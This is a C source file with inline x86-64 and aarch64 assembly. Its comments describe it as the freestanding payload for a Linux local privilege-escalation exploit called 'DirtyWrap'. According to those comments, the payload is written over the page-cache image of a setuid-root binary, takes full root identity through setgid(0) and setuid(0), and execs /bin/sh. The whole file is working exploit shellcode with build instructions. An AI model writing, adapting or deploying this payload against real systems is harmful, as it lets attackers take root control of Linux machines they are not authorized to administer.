/*
 * SPDX-License-Identifier: MIT
 *
 * Dirty Wrap - tiny freestanding payload embedded into DirtyWrap.
 *
 * This file is linked as a static, libc-free ELF and written over the first
 * bytes of the target's page-cache image. The kernel still sees the target
 * inode's setuid-root bit, so the payload starts with euid 0. It converts
 * that into a full root identity and execs /bin/sh.
 *
 * Supported payload architectures: x86-64 and aarch64. Cross-compile the
 * whole project with the matching toolchain, e.g.:
 *   make CC=aarch64-linux-gnu-gcc
 */

#include <asm/unistd.h>

#define STRINGIFY_IMPL(x) #x
#define STRINGIFY(x) STRINGIFY_IMPL(x)

#if defined(__x86_64__)
__asm__(
    ".text\n"
    ".global _start\n"
    ".type _start, @function\n"
    "_start:\n"
    "xor %edi, %edi\n"        /* setgid(0) */
    "mov $" STRINGIFY(__NR_setgid) ", %eax\n"
    "syscall\n"
    "xor %edi, %edi\n"        /* setuid(0) */
    "mov $" STRINGIFY(__NR_setuid) ", %eax\n"
    "syscall\n"
    "xor %edx, %edx\n"        /* envp = NULL */
    "push %rdx\n"
    "movabs $0x0068732f6e69622f, %rax\n" /* "/bin/sh\\0" */
    "push %rax\n"
    "mov %rsp, %rdi\n"        /* path = "/bin/sh" */
    "push %rdx\n"             /* argv[1] = NULL */
    "push %rdi\n"             /* argv[0] = "/bin/sh" */
    "mov %rsp, %rsi\n"        /* argv */
    "mov $" STRINGIFY(__NR_execve) ", %eax\n" /* execve */
    "syscall\n"
    "mov $" STRINGIFY(__NR_exit) ", %eax\n"   /* exit(0) if execve fails */
    "xor %edi, %edi\n"
    "syscall\n");
#elif defined(__aarch64__)
__asm__(
    ".text\n"
    ".global _start\n"
    ".type _start, @function\n"
    "_start:\n"
    "mov x0, #0\n"            /* setgid(0) */
    "mov x8, #" STRINGIFY(__NR_setgid) "\n"
    "svc #0\n"
    "mov x0, #0\n"            /* setuid(0) */
    "mov x8, #" STRINGIFY(__NR_setuid) "\n"
    "svc #0\n"
    "adr x3, 2f\n"            /* x3 = "/bin/sh" */
    "str xzr, [sp, #-16]!\n"  /* argv[1] = NULL */
    "str x3, [sp, #-16]!\n"   /* argv[0] = "/bin/sh" */
    "mov x0, x3\n"            /* path */
    "mov x1, sp\n"            /* argv */
    "mov x2, #0\n"            /* envp = NULL */
    "mov x8, #" STRINGIFY(__NR_execve) "\n" /* execve */
    "svc #0\n"
    "mov x8, #" STRINGIFY(__NR_exit) "\n"   /* exit(0) if execve fails */
    "svc #0\n"
    "2:\n"
    ".asciz \"/bin/sh\"\n");
#else
#error "unsupported payload architecture (supported: x86-64, aarch64)"
#endif
